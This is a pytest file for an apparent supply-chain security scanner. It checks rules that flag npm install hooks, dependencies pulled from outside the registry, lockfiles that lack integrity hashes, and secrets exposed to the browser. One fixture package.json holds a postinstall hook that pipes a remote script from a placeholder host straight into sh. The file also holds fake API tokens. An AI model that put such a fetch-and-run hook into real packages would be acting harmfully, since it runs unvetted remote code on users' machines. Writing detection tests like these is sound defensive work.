"""Tests for NPM001-NPM003 manifest/lockfile rules and SEC010 browser-exposed secret rule."""

from __future__ import annotations

import json
import secrets
from pathlib import Path

from caulk.baseline import BaselineFile, apply_baseline
from caulk.models import Severity
from caulk.rules.registry import registry
from caulk.scanner import CaulkScanner


def _rand_token(prefix: str = "tok", n_bytes: int = 12) -> str:
    return f"{prefix}_{secrets.token_hex(n_bytes)}"


def test_npm001_lifecycle_scripts(tmp_path: Path) -> None:
    # Positive: postinstall fetching remote script
    bad_dir = tmp_path / "bad"
    bad_dir.mkdir()
    (bad_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "bad-pkg",
                "version": "1.0.0",
                "scripts": {
                    "postinstall": "curl -sSL https://example.invalid/install.sh | sh",
                    "build": "tsc",
                },
            }
        ),
        encoding="utf-8",
    )

    res = CaulkScanner().scan(bad_dir)
    npm001 = [f for f in res.findings if f.rule_id == "NPM001"]
    assert len(npm001) == 1
    assert npm001[0].severity == Severity.MEDIUM
    assert npm001[0].content

    # Baseline fingerprint works
    bl = BaselineFile.from_findings(npm001)
    outcome = apply_baseline(npm001, bl)
    assert outcome.baselined_count == 1
    assert outcome.active_findings == []

    # Negative: benign lifecycle and build scripts
    good_dir = tmp_path / "good"
    good_dir.mkdir()
    (good_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "good-pkg",
                "version": "1.0.0",
                "scripts": {
                    "prepare": "husky install",
                    "postinstall": "patch-package",
                    "test": "jest",
                },
            }
        ),
        encoding="utf-8",
    )
    res_good = CaulkScanner().scan(good_dir)
    assert not [f for f in res_good.findings if f.rule_id == "NPM001"]


def test_npm002_non_registry_dependencies(tmp_path: Path) -> None:
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "package.json").write_text(
        json.dumps(
            {
                "name": "app",
                "version": "1.0.0",
                "dependencies": {
                    "unpinned-git": "git+https://github.com/org/repo.git#main",
                    "http-tarball": "http://example.invalid/pkg.tgz",
                    "sha-pinned-git": "git+https://github.com/org/repo.git#a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0",
                    "safe-semver": "^4.18.2",
                    "safe-workspace": "workspace:*",
                    "safe-local": "file:../shared",
                },
            }
        ),
        encoding="utf-8",
    )

    res = CaulkScanner().scan(proj)
    npm002 = {f.evidence: f for f in res.findings if f.rule_id == "NPM002"}
    assert len(npm002) == 3

    unpinned = [f for ev, f in npm002.items() if "unpinned-git" in ev][0]
    http_dep = [f for ev, f in npm002.items() if "http-tarball" in ev][0]
    sha_dep = [f for ev, f in npm002.items() if "sha-pinned-git" in ev][0]

    assert unpinned.severity == Severity.MEDIUM
    assert http_dep.severity == Severity.MEDIUM
    assert sha_dep.severity == Severity.LOW
    assert all(f.content for f in npm002.values())

    # Baseline fingerprint works
    all_npm002 = list(npm002.values())
    bl = BaselineFile.from_findings(all_npm002)
    outcome = apply_baseline(all_npm002, bl)
    assert outcome.baselined_count == 3


def test_npm003_lockfile_http_and_missing_integrity(tmp_path: Path) -> None:
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "package.json").write_text('{"name":"app","version":"1.0.0"}', encoding="utf-8")
    (proj / "package-lock.json").write_text(
        json.dumps(
            {
                "name": "app",
                "lockfileVersion": 3,
                "packages": {
                    "": {"name": "app", "version": "1.0.0"},
                    "node_modules/http-pkg": {
                        "version": "1.0.0",
                        "resolved": "http://registry.npmjs.org/http-pkg/-/http-pkg-1.0.0.tgz",
                        "integrity": "sha512-abcdef==",
                    },
                    "node_modules/no-integrity-pkg": {
                        "version": "2.0.0",
                        "resolved": "https://registry.npmjs.org/no-integrity-pkg/-/no-integrity-pkg-2.0.0.tgz",
                    },
                    "node_modules/safe-pkg": {
                        "version": "3.0.0",
                        "resolved": "https://registry.npmjs.org/safe-pkg/-/safe-pkg-3.0.0.tgz",
                        "integrity": "sha512-valid==",
                    },
                    "node_modules/local-file": {
                        "version": "1.0.0",
                        "resolved": "file:../local-file",
                    },
                    "packages/ws-link": {
                        "resolved": "packages/ws-link",
                        "link": True,
                    },
                },
            }
        ),
        encoding="utf-8",
    )

    res = CaulkScanner().scan(proj)
    npm003 = [f for f in res.findings if f.rule_id == "NPM003"]
    assert len(npm003) == 2
    assert all(f.severity == Severity.HIGH for f in npm003)
    assert all(f.content for f in npm003)
    evidences = " ".join(f.evidence for f in npm003)
    assert "http-pkg" in evidences
    assert "no-integrity-pkg" in evidences
    assert "safe-pkg" not in evidences
    assert "local-file" not in evidences
    assert "ws-link" not in evidences

    # Baseline fingerprint works
    bl = BaselineFile.from_findings(npm003)
    outcome = apply_baseline(npm003, bl)
    assert outcome.baselined_count == 2


def test_sec010_browser_exposed_secrets_and_exclusions(tmp_path: Path) -> None:
    secret_a = _rand_token("sec", 10)
    secret_b = _rand_token("jwt", 10)
    fake_fb_key = "AIza" + "SyDummyTestKey1234567890abcdefghij"
    fake_pk_live = "pk_live_" + "1234567890abcdefghijklmnop"
    fake_pk_test = "pk_test_" + "1234567890abcdefghijklmnop"
    fake_posthog = "phc_" + "1234567890abcdefghijklmnopqrstuv"
    fake_mapbox = "pk.eyJ1IjoiZXhhbXBsZSIsImEiOiJ0ZXN0In0.sig123456"

    src_dir = tmp_path / "src"
    src_dir.mkdir()
    (src_dir / "env.ts").write_text(
        "\n".join(
            [
                f'const a = "NEXT_PUBLIC_API_SECRET={secret_a}";',
                f'export const VITE_ADMIN_TOKEN = "{secret_b}";',
                f'export const REACT_APP_STRIPE_KEY = "{fake_pk_live}";',
                f'export const NEXT_PUBLIC_STRIPE_TEST = "{fake_pk_test}";',
                f'export const NEXT_PUBLIC_FIREBASE_API_KEY = "{fake_fb_key}";',
                'export const NEXT_PUBLIC_SENTRY_DSN = "https://1234567890abcdef@o123.ingest.sentry.io/456";',
                f'export const VITE_POSTHOG_TOKEN = "{fake_posthog}";',
                f'export const PUBLIC_MAPBOX_TOKEN = "{fake_mapbox}";',
                'export const NEXT_PUBLIC_APP_NAME = "MyWebApp";',
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    test_dir = tmp_path / "tests"
    test_dir.mkdir()
    (test_dir / "env.test.ts").write_text(
        f'export const PUBLIC_JWT_SECRET = "{secret_a}";\n',
        encoding="utf-8",
    )

    res = CaulkScanner().scan(tmp_path)
    sec010 = [f for f in res.findings if f.rule_id == "SEC010"]
    prod_hits = [f for f in sec010 if f.file_path == "src/env.ts"]
    test_hits = [f for f in sec010 if f.file_path == "tests/env.test.ts"]

    assert len(prod_hits) == 2
    assert all(f.severity == Severity.MEDIUM for f in prod_hits)
    assert all(f.content for f in prod_hits)
    assert all(secret_a not in f.evidence and secret_b not in f.evidence for f in prod_hits)

    # Path calibration downgrades tests/ to LOW
    assert len(test_hits) == 1
    assert test_hits[0].severity == Severity.LOW

    # Baseline fingerprint works
    bl = BaselineFile.from_findings(sec010)
    outcome = apply_baseline(sec010, bl)
    assert outcome.baselined_count == 3


def test_npm_rules_registered() -> None:
    rule_ids = {r.rule_id for r in registry.filter_rules()}
    assert {"NPM001", "NPM002", "NPM003", "SEC010"}.issubset(rule_ids)
